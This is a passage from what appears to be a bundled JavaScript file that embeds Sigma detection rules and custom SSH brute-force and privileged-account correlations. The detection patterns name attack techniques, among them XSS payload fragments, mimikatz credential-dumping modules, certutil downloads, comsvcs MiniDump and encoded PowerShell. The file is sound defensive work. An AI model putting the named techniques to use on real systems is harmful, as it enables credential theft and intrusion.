    - https://web.archive.org/web/20251215224505/https://github.com/payloadbox/xss-payload-list
    - https://portswigger.net/web-security/cross-site-scripting/contexts
author: Saw Win Naung, Nasreddine Bencherchali
date: 2021-08-15
modified: 2022-06-14
tags:
    - attack.initial-access
    - attack.t1189
logsource:
    category: webserver
detection:
    select_method:
        cs-method: 'GET'
    keywords:
        - '=<script>'
        - '=%3Cscript%3E'
        - '=%253Cscript%253E'
        - '<iframe '
        - '%3Ciframe '
        - '<svg '
        - '%3Csvg '
        - 'document.cookie'
        - 'document.domain'
        - ' onerror='
        - ' onresize='
        - ' onload="'
        - 'onmouseover='
        - '\${alert'
        - 'javascript:alert'
        - 'javascript%3Aalert'
    filter:
        sc-status: 404
    condition: select_method and keywords and not filter
falsepositives:
    - JavaScripts,CSS Files and PNG files
    - User searches in search boxes of the respective website
    - Internal vulnerability scanners can cause some serious FPs when used, if you experience a lot of FPs due to this think of adding more filters such as "User Agent" strings and more response codes
level: high
`,cr=`title: Suspicious Download Via Certutil.EXE
id: 19b08b1c-861d-4e75-a1ef-ea0c1baf202b
related:
    - id: 13e6fe51-d478-4c7e-b0f2-6da9b400a829
      type: similar
status: test
description: Detects the execution of certutil with certain flags that allow the utility to download files.
references:
    - https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil
    - https://forensicitguy.github.io/agenttesla-vba-certutil-download/
    - https://news.sophos.com/en-us/2021/04/13/compromised-exchange-server-hosting-cryptojacker-targeting-other-exchange-servers/
    - https://twitter.com/egre55/status/1087685529016193025
    - https://lolbas-project.github.io/lolbas/Binaries/Certutil/
    - https://www.hexacorn.com/blog/2020/08/23/certutil-one-more-gui-lolbin
author: Florian Roth (Nextron Systems), Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems)
date: 2023-02-15
modified: 2025-12-01
tags:
    - attack.stealth
    - attack.t1027
    - attack.command-and-control
    - attack.t1105
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\\certutil.exe'
        - OriginalFileName: 'CertUtil.exe'
    selection_flags:
        CommandLine|contains:
            - 'urlcache '
            - 'verifyctl '
            - 'URL '
    selection_http:
        CommandLine|contains: 'http'
    condition: all of selection_*
falsepositives:
    - Unknown
level: medium
regression_tests_path: regression_data/rules/windows/process_creation/proc_creation_win_certutil_download/info.yml
`,lr=`title: Suspicious High IntegrityLevel Conhost Legacy Option
id: 3037d961-21e9-4732-b27a-637bcc7bf539
status: test
description: ForceV1 asks for information directly from the kernel space. Conhost connects to the console application. High IntegrityLevel means the process is running with elevated privileges, such as an Administrator context.
references:
    - https://cybercryptosec.medium.com/covid-19-cyber-infection-c615ead7c29
    - https://thedfirreport.com/2022/04/04/stolen-images-campaign-ends-in-conti-ransomware/
    - https://learn.microsoft.com/en-us/windows/win32/secauthz/mandatory-integrity-control
author: frack113
date: 2022-12-09
modified: 2024-12-01
tags:
    - attack.stealth
    - attack.t1202
logsource:
    product: windows
    category: process_creation
detection:
    selection:
        IntegrityLevel:
            - 'High'
            - 'S-1-16-12288'
        CommandLine|contains|all:
            - 'conhost.exe'
            - '0xffffffff'
            - '-ForceV1'
    condition: selection
falsepositives:
    - Very Likely, including launching cmd.exe via Run As Administrator
level: informational
`,ur=`title: HackTool - Mimikatz Execution
id: a642964e-bead-4bed-8910-1bb4d63e3b4d
status: test
description: Detection well-known mimikatz command line arguments
references:
    - https://www.slideshare.net/heirhabarov/hunting-for-credentials-dumping-in-windows-environment
    - https://tools.thehacker.recipes/mimikatz/modules
author: Teymur Kheirkhabarov, oscd.community, David ANDRE (additional keywords), Tim Shelton
date: 2019-10-22
modified: 2023-02-21
tags:
    - attack.credential-access
    - attack.t1003.001
    - attack.t1003.002
    - attack.t1003.004
    - attack.t1003.005
    - attack.t1003.006
logsource:
    category: process_creation
    product: windows
detection:
    selection_tools_name:
        CommandLine|contains:
            - 'DumpCreds'
            - 'mimikatz'
    selection_function_names: # To cover functions from modules that are not in module_names
        CommandLine|contains:
            - '::aadcookie' # misc module
            - '::detours' # misc module
            - '::memssp' # misc module
            - '::mflt' # misc module
            - '::ncroutemon' # misc module
            - '::ngcsign' # misc module
            - '::printnightmare' # misc module
            - '::skeleton' # misc module
            - '::preshutdown'  # service module
            - '::mstsc'  # ts module
            - '::multirdp'  # ts module
    selection_module_names:
        CommandLine|contains:
            - 'rpc::'
            - 'token::'
            - 'crypto::'
            - 'dpapi::'
            - 'sekurlsa::'
            - 'kerberos::'
            - 'lsadump::'
            - 'privilege::'
            - 'process::'
            - 'vault::'
    condition: 1 of selection_*
falsepositives:
    - Unlikely
level: high
regression_tests_path: regression_data/rules/windows/process_creation/proc_creation_win_hktl_mimikatz_command_line/info.yml
`,dr=`title: MSHTA Execution with Suspicious File Extensions
id: cc7abbd0-762b-41e3-8a26-57ad50d2eea3
status: test
description: |
    Detects execution of mshta.exe with file types that looks like they do not typically represent HTA (HTML Application) content,
    such as .png, .jpg, .zip, .pdf, and others, which are often polyglots. MSHTA is a legitimate Windows utility for executing HTML Applications
    containing VBScript or JScript. Threat actors often abuse this lolbin utility to download and
    execute malicious scripts disguised as benign files or hosted under misleading extensions to evade detection.
references:
    - http://blog.sevagas.com/?Hacking-around-HTA-files
    - https://0x00sec.org/t/clientside-exploitation-in-2018-how-pentesting-has-changed/7356
    - https://learn.microsoft.com/en-us/previous-versions/dotnet/framework/data/xml/xslt/xslt-stylesheet-scripting-using-msxsl-script
    - https://medium.com/tsscyber/pentesting-and-hta-bypassing-powershell-constrained-language-mode-53a42856c997
    - https://web.archive.org/web/20220815000641/https://twitter.com/mattifestation/status/1326228491302563846
    - https://www.virustotal.com/gui/file/c1f27d9795a2eba630db8a043580a0761798f06370fb1317067805f8a845b00c
author: Diego Perez (@darkquassar), Markus Neis, Swisscom (Improve Rule), Swachchhanda Shrawan Poudel (Nextron Systems)
date: 2019-02-22
modified: 2025-05-12
tags:
    - attack.stealth
    - attack.t1140
    - attack.t1218.005
    - attack.execution
    - attack.t1059.007
    - cve.2020-1599
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith: '\\mshta.exe'
        - OriginalFileName: 'mshta.exe'
    selection_cli:
        CommandLine|contains:
            - '.7z'
            - '.avi'
            - '.bat'
            - '.bmp'
            - '.conf'
            - '.csv'
            - '.dll'
            - '.doc'
            - '.gif'
            - '.gz'
            - '.ini'
            - '.jpe'
            - '.jpg'
            - '.json'
            - '.lnk'
            - '.log'
            - '.mkv'
            - '.mp3'
            - '.mp4'
            - '.pdf'
            - '.png'
            - '.ppt'
            - '.rar'
            - '.rtf'
            - '.svg'
            - '.tar'
            - '.tmp'
            - '.txt'
            - '.xls'
            - '.xml'
            - '.yaml'
            - '.yml'
            - '.zip'
            - 'vbscript'
            # - '.chm'  # could be prone to false positives
            # - '.exe'
    condition: all of selection_*
falsepositives:
    - False positives depend on scripts and administrative tools used in the monitored environment
level: high
`,fr=`title: New User Created Via Net.EXE
id: cd219ff3-fa99-45d4-8380-a7d15116c6dc
related:
    - id: b9f0e6f5-09b4-4358-bae4-08408705bd5c
      type: similar
status: test
description: Identifies the creation of local users via the net.exe command.
references:
    - https://eqllib.readthedocs.io/en/latest/analytics/014c3f51-89c6-40f1-ac9c-5688f26090ab.html
    - https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1136.001/T1136.001.md
author: Endgame, JHasenbusch (adapted to Sigma for oscd.community)
date: 2018-10-30
modified: 2023-02-21
tags:
    - attack.persistence
    - attack.t1136.001
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith:
              - '\\net.exe'
              - '\\net1.exe'
        - OriginalFileName:
              - 'net.exe'
              - 'net1.exe'
    selection_cli:
        CommandLine|contains|all:
            - 'user'
            - 'add'
    condition: all of selection_*
falsepositives:
    - Legitimate user creation.
    - Better use event IDs for user creation rather than command line rules.
level: medium
`,pr=`title: Suspicious Binary In User Directory Spawned From Office Application
id: aa3a6f94-890e-4e22-b634-ffdfd54792cc
status: test
description: Detects an executable in the users directory started from one of the Microsoft Office suite applications (Word, Excel, PowerPoint, Publisher, Visio)
references:
    - https://blog.morphisec.com/fin7-not-finished-morphisec-spots-new-campaign
    - https://www.virustotal.com/gui/file/23160972c6ae07f740800fa28e421a81d7c0ca5d5cab95bc082b4a986fbac57
author: Jason Lynch
date: 2019-04-02
modified: 2023-02-04
tags:
    - attack.execution
    - attack.t1204.002
    - attack.g0046
    - car.2013-05-002
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        ParentImage|endswith:
            - '\\WINWORD.EXE'
            - '\\EXCEL.EXE'
            - '\\POWERPNT.exe'
            - '\\MSPUB.exe'
            - '\\VISIO.exe'
            - '\\MSACCESS.exe'
            - '\\EQNEDT32.exe'
            # - '\\OUTLOOK.EXE' too many FPs
        Image|startswith: 'C:\\users\\'
        Image|endswith: '.exe'
    filter:
        Image|endswith: '\\Teams.exe'
    condition: selection and not filter
falsepositives:
    - Unknown
level: high
`,mr=`title: Suspicious Encoded PowerShell Command Line
id: ca2092a1-c273-4878-9b4b-0d60115bf5ea
status: test
description: Detects suspicious powershell process starts with base64 encoded commands (e.g. Emotet)
references:
    - https://app.any.run/tasks/6217d77d-3189-4db2-a957-8ab239f3e01e
author: Florian Roth (Nextron Systems), Markus Neis, Jonhnathan Ribeiro, Daniil Yugoslavskiy, Anton Kutepov, oscd.community
date: 2018-09-03
modified: 2023-04-06
tags:
    - attack.execution
    - attack.t1059.001
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        - Image|endswith:
              - '\\powershell.exe'
              - '\\pwsh.exe'
        - OriginalFileName:
              - 'PowerShell.EXE'
              - 'pwsh.dll'
    selection_cli_enc:
        CommandLine|contains: ' -e' # covers -en and -enc
    selection_cli_content:
        CommandLine|contains:
            - ' JAB'
            - ' SUVYI'
            - ' SQBFAFgA'
            - ' aQBlAHgA'
            - ' aWV4I'
            - ' IAA'
            - ' IAB'
            - ' UwB'
            - ' cwB'
    selection_standalone:
        CommandLine|contains:
            - '.exe -ENCOD '
            - ' BA^J e-' # Reversed
    filter_optional_remote_signed:
        CommandLine|contains: ' -ExecutionPolicy remotesigned '
    condition: selection_img and (all of selection_cli_* or selection_standalone) and not 1 of filter_optional_*
level: high
regression_tests_path: regression_data/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd/info.yml
`,hr=`title: Scripting/CommandLine Process Spawned Regsvr32
id: ab37a6ec-6068-432b-a64e-2c7bf95b1d22
related:
    - id: 8e2b24c9-4add-46a0-b4bb-0057b4e6187d
      type: obsolete
status: test
description: Detects various command line and scripting engines/processes such as "PowerShell", "Wscript", "Cmd", etc. spawning a "regsvr32" instance.
references:
    - https://web.archive.org/web/20171001085340/https://subt0x10.blogspot.com/2017/04/bypass-application-whitelisting-script.html
    - https://app.any.run/tasks/34221348-072d-4b70-93f3-aa71f6ebecad/
author: Florian Roth (Nextron Systems), Nasreddine Bencherchali (Nextron Systems)
date: 2023-05-26
tags:
    - attack.stealth
    - attack.t1218.010
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        ParentImage|endswith:
            - '\\cmd.exe'
            - '\\cscript.exe'
            - '\\mshta.exe'
            - '\\powershell_ise.exe'
            - '\\powershell.exe'
            - '\\pwsh.exe'
            - '\\wscript.exe'
        Image|endswith: '\\regsvr32.exe'
    filter_main_rpcproxy:
        ParentImage: C:\\Windows\\System32\\cmd.exe
        CommandLine|endswith: ' /s C:\\Windows\\System32\\RpcProxy\\RpcProxy.dll'
    condition: selection and not 1 of filter_main_*
falsepositives:
    - Legitimate ".bat", ".hta", ".ps1" or ".vbs" scripts leverage legitimately often. Apply additional filter and exclusions as necessary
    - Some legitimate Windows services
level: medium # Can be reduced to low if you experience a ton of FP
`,gr=`title: Potentially Suspicious Rundll32 Activity
id: e593cf51-88db-4ee1-b920-37e89012a3c9
status: test
description: Detects suspicious execution of rundll32, with specific calls to some DLLs with known LOLBIN functionalities
references:
    - http://www.hexacorn.com/blog/2017/05/01/running-programs-via-proxy-jumping-on-a-edr-bypass-trampoline/
    - https://twitter.com/Hexacorn/status/885258886428725250
    - https://gist.github.com/ryhanson/227229866af52e2d963cf941af135a52
    - https://twitter.com/nas_bench/status/1433344116071583746 # dfshim.dll,ShOpenVerbShortcut
    - https://twitter.com/eral4m/status/1479106975967240209 # scrobj.dll,GenerateTypeLib
    - https://twitter.com/eral4m/status/1479080793003671557 # shimgvw.dll,ImageView_Fullscreen
author: juju4, Jonhnathan Ribeiro, oscd.community, Nasreddine Bencherchali (Nextron Systems)
date: 2019-01-16
modified: 2023-05-17
tags:
    - attack.stealth
    - attack.t1218.011
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        - CommandLine|contains|all:
              - 'javascript:'
              - '.RegisterXLL'
        - CommandLine|contains|all:
              - 'url.dll'
              - 'OpenURL'
        - CommandLine|contains|all:
              - 'url.dll'
              - 'OpenURLA'
        - CommandLine|contains|all:
              - 'url.dll'
              - 'FileProtocolHandler'
        - CommandLine|contains|all:
              - 'zipfldr.dll'
              - 'RouteTheCall'
        - CommandLine|contains|all:
              - 'shell32.dll'
              - 'Control_RunDLL'
        - CommandLine|contains|all:
              - 'shell32.dll'
              - 'ShellExec_RunDLL'
        - CommandLine|contains|all:
              - 'mshtml.dll'
              - 'PrintHTML'
        - CommandLine|contains|all:
              - 'advpack.dll'
              - 'LaunchINFSection'
        - CommandLine|contains|all:
              - 'advpack.dll'
              - 'RegisterOCX'
        - CommandLine|contains|all:
              - 'ieadvpack.dll'
              - 'LaunchINFSection'
        - CommandLine|contains|all:
              - 'ieadvpack.dll'
              - 'RegisterOCX'
        - CommandLine|contains|all:
              - 'ieframe.dll'
              - 'OpenURL'
        - CommandLine|contains|all:
              - 'shdocvw.dll'
              - 'OpenURL'
        - CommandLine|contains|all:
              - 'syssetup.dll'
              - 'SetupInfObjectInstallAction'
        - CommandLine|contains|all:
              - 'setupapi.dll'
              - 'InstallHinfSection'
        - CommandLine|contains|all:
              - 'pcwutl.dll'
              - 'LaunchApplication'
        - CommandLine|contains|all:
              - 'dfshim.dll'
              - 'ShOpenVerbApplication'
        - CommandLine|contains|all:
              - 'dfshim.dll'
              - 'ShOpenVerbShortcut'
        - CommandLine|contains|all:
              - 'scrobj.dll'
              - 'GenerateTypeLib'
              - 'http'
        - CommandLine|contains|all:
              - 'shimgvw.dll'
              - 'ImageView_Fullscreen'
              - 'http'
        - CommandLine|contains|all:
              - 'comsvcs.dll'
              - 'MiniDump'
    filter_main_screensaver:
        CommandLine|contains: 'shell32.dll,Control_RunDLL desk.cpl,screensaver,@screensaver'
    filter_main_parent_cpl:  # Settings
        ParentImage: 'C:\\Windows\\System32\\control.exe'
        ParentCommandLine|contains: '.cpl'
        CommandLine|contains|all:
            - 'Shell32.dll'
            - 'Control_RunDLL'
            - '.cpl'
    filter_main_startmenu:
        ParentImage: 'C:\\Windows\\System32\\control.exe'
        CommandLine|startswith: '"C:\\Windows\\system32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Windows\\System32\\'
        CommandLine|endswith: '.cpl",'
    condition: selection and not 1 of filter_main_*
falsepositives:
    - False positives depend on scripts and administrative tools used in the monitored environment
level: medium
regression_tests_path: regression_data/rules/windows/process_creation/proc_creation_win_rundll32_susp_activity/info.yml
`;function _r(e){let t=e>>>0;return()=>{t=t+1831565813>>>0;let e=t;return e=Math.imul(e^e>>>15,e|1),e^=e+Math.imul(e^e>>>7,e|61),((e^e>>>14)>>>0)/4294967296}}function b(e,t,n){return t+Math.floor(e()*(n-t+1))}function x(e,t){let n=t[Math.floor(e()*t.length)];if(n===void 0)throw Error(`pick from an empty list`);return n}function vr(e,t){let n=``;for(let r=0;r<t;r+=1)n+=Math.floor(e()*16).toString(16);return n}function yr(e,t){let n=Math.max(0,Math.floor(e)).toString(16).padStart(12,`0`).slice(-12),r=(8+Math.floor(t()*4)).toString(16);return`${n.slice(0,8)}-${n.slice(8,12)}-7${vr(t,3)}-${r}${vr(t,3)}-${vr(t,12)}`}var br=e=>({type:`sigma`,buildingBlock:!1,...e}),xr=e=>({type:`correlation`,buildingBlock:!1,logsource:null,...e}),Sr=[br({id:`5ab518e4-b4bf-44a2-9874-a8e86a590287`,name:`centinela-ssh-auth-failure`,title:`SSH authentication failure`,description:`A failed SSH login. Building block for the brute-force and spraying correlations.`,level:`low`,tags:[`attack.credential-access`,`attack.t1110`],logsource:{product:`linux`,service:`sshd`},falsepositives:[`Users mistyping their password`],buildingBlock:!0,body:`detection:
  selection:
    event.action: ssh_login
    event.outcome: failure
  condition: selection`}),br({id:`5a38afe9-6011-4196-adb3-a12029a56d4b`,name:`centinela-ssh-auth-success`,title:`SSH authentication success`,description:`A successful SSH login. Building block for brute force followed by success.`,level:`informational`,tags:[`attack.initial-access`,`attack.t1078`],logsource:{product:`linux`,service:`sshd`},falsepositives:[`Every legitimate login`],buildingBlock:!0,body:`detection:
  selection:
    event.action: ssh_login
    event.outcome: success
  condition: selection`}),br({id:`d82f46bc-faa1-4ac6-812b-624423374741`,name:`centinela-sudo-auth-failure`,title:`sudo authentication failure`,description:`A user typed a wrong password for sudo.`,level:`low`,tags:[`attack.privilege-escalation`,`attack.t1548.003`],logsource:{product:`linux`,service:`sudo`},falsepositives:[`Administrators mistyping their password`],body:`detection:
  selection:
    event.action: sudo_auth_failure
  condition: selection`}),br({id:`b7b1255e-2d9d-4c62-ae0f-b373fd8a9212`,name:`centinela-sudo-user-not-in-sudoers`,title:`sudo attempt by a user not in sudoers`,description:`A user who is not allowed to use sudo tried to run a command as another user.`,level:`medium`,tags:[`attack.privilege-escalation`,`attack.t1548.003`],logsource:{product:`linux`,service:`sudo`},falsepositives:[`New staff before their access is granted`],body:`detection:
  selection:
    event.action: sudo_not_in_sudoers
  condition: selection`}),br({id:`8d3f3d97-2797-45e9-b373-2dc2048a4c73`,name:`centinela-user-created`,title:`Local user account created`,description:`useradd created a new local account.`,level:`low`,tags:[`attack.persistence`,`attack.t1136.001`],logsource:{product:`linux`,service:`auth`},falsepositives:[`Provisioning of new staff or service accounts`],body:`detection:
  selection:
    event.action: user_created
  condition: selection`}),br({id:`00628cb9-34ac-4c3e-9bf0-decb6f84701f`,name:`centinela-user-added-to-privileged-group`,title:`User added to a privileged group`,description:`A user was added to sudo, wheel, adm or root.`,level:`medium`,tags:[`attack.persistence`,`attack.t1098`],logsource:{product:`linux`,service:`auth`},falsepositives:[`Planned promotion of an administrator`],body:`detection:
  selection:
    event.action: user_added_to_group
    group.name:
      - sudo
      - wheel
      - adm
      - root
  condition: selection`}),br({id:`8e9fef2b-c4a4-4ce5-845f-d43072dc03b4`,name:`centinela-web-not-found`,title:`Web request answered 404`,description:`A request for a missing resource. Building block for the scanning correlation.`,level:`informational`,tags:[`attack.reconnaissance`,`attack.t1595.002`],logsource:{category:`webserver`},falsepositives:[`Broken links and crawlers`],buildingBlock:!0,body:`detection:
  selection:
    http.response.status_code: 404
  condition: selection`}),xr({id:`6c1f0b6e-5f5a-4e61-9a0e-1f2b3c4d5e6f`,name:`centinela-ssh-bruteforce`,title:`SSH brute force from a single source`,description:`Ten or more failed SSH logins from one source IP within five minutes.`,level:`high`,tags:[`attack.credential-access`,`attack.t1110.001`],falsepositives:[`Automation retrying with an expired password`],body:`correlation:
  type: event_count
  rules:
    - centinela-ssh-auth-failure
  group-by:
    - source.ip
    - host.name
  timespan: 5m
  condition:
    gte: 10
  generate: false`}),xr({id:`51acc743-fd6b-4807-b520-903760961efb`,name:`centinela-ssh-password-spraying`,title:`SSH password spraying from a single source`,description:`Failed SSH logins for ten or more different users from one source within ten minutes.`,level:`high`,tags:[`attack.credential-access`,`attack.t1110.003`],falsepositives:[`A misconfigured jump host trying many accounts`],body:`correlation:
  type: value_count
  rules:
    - centinela-ssh-auth-failure
  group-by:
    - source.ip
  timespan: 10m
  condition:
    gte: 10
    field: user.name
  generate: false`}),xr({id:`1751f556-a4e2-493f-a475-ead6e0163909`,name:`centinela-ssh-bruteforce-success`,title:`SSH brute force followed by a successful login`,description:`A source that triggered the brute-force correlation then logged in successfully.`,level:`critical`,tags:[`attack.credential-access`,`attack.t1110.001`,`attack.initial-access`,`attack.t1078`],falsepositives:[`Unlikely`],body:`correlation:
  type: temporal_ordered
  rules:
    - centinela-ssh-bruteforce
    - centinela-ssh-auth-success
  group-by:
    - source.ip
  timespan: 30m
  generate: false`}),xr({id:`5433ea22-e63b-4e9f-8543-10d546176f23`,name:`centinela-privileged-account-created`,title:`Account created and added to a privileged group`,description:`A new local account joined a privileged group within ten minutes of its creation.`,level:`high`,tags:[`attack.persistence`,`attack.t1136.001`,`attack.t1098`],falsepositives:[`Provisioning of a new administrator`],body:`correlation:
  type: temporal_ordered
  rules:
    - centinela-user-created
    - centinela-user-added-to-privileged-group
  group-by:
    - user.name
    - host.name
  timespan: 10m
  generate: true`}),xr({id:`63558a21-d346-4bf6-9f99-5ea7bc5fb1b8`,name:`centinela-web-scanning-burst`,title:`Burst of 404 responses from one client`,description:`Fifty or more 404 responses for one client within two minutes: content discovery.`,level:`medium`,tags:[`attack.reconnaissance`,`attack.t1595.002`],falsepositives:[`A broken deployment referencing missing assets`],body:`correlation:
  type: event_count
  rules:
    - centinela-web-not-found
  group-by:
    - source.ip
    - host.name
  timespan: 2m
  condition:
    gte: 50
  generate: false`})];function Cr(e){let t=[`title: ${e.title}`,`id: ${e.id}`,`name: ${e.name}`,`status: experimental`,`description: ${e.description}`,`author: DavidRamPari`,`date: 2026-10-25`,`tags:`,...e.tags.map(e=>`  - ${e}`)];if(e.logsource){t.push(`logsource:`);for(let[n,r]of Object.entries(e.logsource))t.push(`  ${n}: ${r}`)}return t.push(e.body,`falsepositives:`,...e.falsepositives.map(e=>`  - ${e}`)),t.push(`level: ${e.level}`,``),t.join(`
`)}var wr=[{path:`rules/sigma/linux/builtin/clamav/lnx_clamav_relevant_message.yml`,id:`36aa86ca-fd9d-4456-814e-d3b1b8e1e0bb`,name:null,title:`Relevant ClamAV Message`,description:`Detects relevant ClamAV messages`,status:`stable`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/ossec/ossec-hids/blob/1ecffb1b884607cb12e619f9ab3c04f530801083/etc/rules/clam_av_rules.xml`],date:`2017-03-01`,modified:null,tags:[`attack.resource-development`,`attack.t1588.001`],logsource:{product:`linux`,service:`clamav`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/cron/lnx_cron_crontab_file_modification.yml`,id:`af202fd3-7bff-4212-a25a-fb34606cfcbe`,name:null,title:`Modifying Crontab`,description:`Detects suspicious modification of crontab file.`,status:`test`,level:`medium`,author:`Pawel Mazur`,references:[`https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1053.003/T1053.003.md`],date:`2022-04-16`,modified:null,tags:[`attack.privilege-escalation`,`attack.execution`,`attack.persistence`,`attack.t1053.003`],logsource:{product:`linux`,service:`cron`},falsepositives:[`Legitimate modification of crontab`]},{path:`rules/sigma/linux/builtin/guacamole/lnx_guacamole_susp_guacamole.yml`,id:`1edd77db-0669-4fef-9598-165bda82826d`,name:null,title:`Guacamole Two Users Sharing Session Anomaly`,description:`Detects suspicious session with two users present`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://research.checkpoint.com/2020/apache-guacamole-rce/`],date:`2020-07-03`,modified:`2021-11-27`,tags:[`attack.credential-access`,`attack.t1212`],logsource:{product:`linux`,service:`guacamole`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_apt_equationgroup_lnx.yml`,id:`41e5c73d-9983-4b69-bd03-e13b67e9623c`,name:null,title:`Equation Group Indicators`,description:`Detects suspicious shell commands used in various Equation Group scripts and tools`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://medium.com/@shadowbrokerss/dont-forget-your-base-867d304a94b1`],date:`2017-04-09`,modified:`2021-11-27`,tags:[`attack.execution`,`attack.g0020`,`attack.t1059.004`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_buffer_overflows.yml`,id:`18b042f0-2ecd-4b6e-9f8d-aa7a7e7de781`,name:null,title:`Buffer Overflow Attempts`,description:`Detects buffer overflow attempts in Unix system log files`,status:`test`,level:`high`,author:`Florian Roth (Nextron Systems)`,references:[`https://github.com/ossec/ossec-hids/blob/1ecffb1b884607cb12e619f9ab3c04f530801083/etc/rules/attack_rules.xml`,`https://docs.oracle.com/cd/E19683-01/816-4883/6mb2joatd/index.html`,`https://www.giac.org/paper/gcih/266/review-ftp-protocol-cyber-defense-initiative/102802`,`https://blu.org/mhonarc/discuss/2001/04/msg00285.php`,`https://rapid7.com/blog/post/2019/02/19/stack-based-buffer-overflow-attacks-what-you-need-to-know/`],date:`2017-03-01`,modified:`2025-03-17`,tags:[`attack.t1068`,`attack.privilege-escalation`],logsource:{product:`linux`},falsepositives:[`Base64 encoded data in log entries`]},{path:`rules/sigma/linux/builtin/lnx_clear_syslog.yml`,id:`e09eb557-96d2-4de9-ba2d-30f712a5afd3`,name:null,title:`Commands to Clear or Remove the Syslog - Builtin`,description:`Detects specific commands commonly used to remove or empty the syslog`,status:`test`,level:`high`,author:`Max Altgelt (Nextron Systems)`,references:[`https://www.virustotal.com/gui/file/fc614fb4bda24ae8ca2c44e812d12c0fab6dd7a097472a35dd12ded053ab8474`],date:`2021-09-10`,modified:`2022-11-26`,tags:[`attack.impact`,`attack.t1565.001`],logsource:{product:`linux`},falsepositives:[`Log rotation`]},{path:`rules/sigma/linux/builtin/lnx_file_copy.yml`,id:`7a14080d-a048-4de8-ae58-604ce58a795b`,name:null,title:`Remote File Copy`,description:`Detects the use of tools that copy files from or to remote systems`,status:`stable`,level:`low`,author:`Ömer Günal`,references:[`https://www.cisa.gov/stopransomware/ransomware-guide`],date:`2020-06-18`,modified:null,tags:[`attack.command-and-control`,`attack.lateral-movement`,`attack.t1105`],logsource:{product:`linux`},falsepositives:[`Legitimate administration activities`]},{path:`rules/sigma/linux/builtin/lnx_ldso_preload_injection.yml`,id:`7e3c4651-c347-40c4-b1d4-d48590fdf684`,name:null,title:`Code Injection by ld.so Preload`,description:"Detects the ld.so preload persistence file. See `man ld.so` for more information.",status:`test`,level:`high`,author:`Christian Burkard (Nextron Systems)`,references:[`https://man7.org/linux/man-pages/man8/ld.so.8.html`],date:`2021-05-05`,modified:`2022-10-09`,tags:[`attack.persistence`,`attack.privilege-escalation`,`attack.execution`,`attack.stealth`,`attack.t1574.006`],logsource:{product:`linux`},falsepositives:[`Rare temporary workaround for library misconfiguration`]},{path:`rules/sigma/linux/builtin/lnx_potential_susp_ebpf_activity.yml`,id:`0fadd880-6af3-4610-b1e5-008dc3a11b8a`,name:null,title:`Potential Suspicious BPF Activity - Linux`,description:`Detects the presence of "bpf_probe_write_user" BPF helper-generated warning messages. Which could be a sign of suspicious eBPF activity on the system.`,status:`test`,level:`high`,author:`Red Canary (idea), Nasreddine Bencherchali`,references:[`https://redcanary.com/blog/ebpf-malware/`,`https://man7.org/linux/man-pages/man7/bpf-helpers.7.html`],date:`2023-01-25`,modified:null,tags:[`attack.persistence`,`attack.stealth`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_privileged_user_creation.yml`,id:`0ac15ec3-d24f-4246-aa2a-3077bb1cf90e`,name:null,title:`Privileged User Has Been Created`,description:`Detects the addition of a new user to a privileged group such as "root" or "sudo"`,status:`test`,level:`high`,author:`Pawel Mazur`,references:[`https://digital.nhs.uk/cyber-alerts/2018/cc-2825`,`https://linux.die.net/man/8/useradd`,`https://github.com/redcanaryco/atomic-red-team/blob/25acadc0b43a07125a8a5b599b28bbc1a91ffb06/atomics/T1136.001/T1136.001.md#atomic-test-5---create-a-new-user-in-linux-with-root-uid-and-gid`],date:`2022-12-21`,modified:`2025-01-21`,tags:[`attack.privilege-escalation`,`attack.persistence`,`attack.t1136.001`,`attack.t1098`],logsource:{product:`linux`},falsepositives:[`Administrative activity`]},{path:`rules/sigma/linux/builtin/lnx_shell_clear_cmd_history.yml`,id:`fdc88d25-96fb-4b7c-9633-c0e417fdbd4e`,name:null,title:`Linux Command History Tampering`,description:`Detects commands that try to clear or tamper with the Linux command history.
This technique is used by threat actors in order to evade defenses and execute commands without them being recorded in files such as "bash_history" or "zsh_history".
`,status:`test`,level:`high`,author:`Patrick Bareiss`,references:[`https://github.com/redcanaryco/atomic-red-team/blob/f339e7da7d05f6057fdfcdd3742bfcf365fee2a9/atomics/T1070.003/T1070.003.md`,`https://www.hackers-arise.com/post/2016/06/20/covering-your-bash-shell-tracks-antiforensics`,`https://www.cadosecurity.com/spinning-yarn-a-new-linux-malware-campaign-targets-docker-apache-hadoop-redis-and-confluence/`],date:`2019-03-24`,modified:`2024-04-17`,tags:[`attack.stealth`,`attack.t1070.003`],logsource:{product:`linux`},falsepositives:[`Unknown`]},{path:`rules/sigma/linux/builtin/lnx_shell_susp_commands.yml`,id:`2aa1440c-9ae9-4d92-84a7-a9e5f5e31695`,name:null,title:`Suspicious Activity in Shell Commands`,description:`Detects suspicious shell commands used in various exploit codes (see references)`,status:`test`,level:`high`,author:`Florian Roth (Nextron 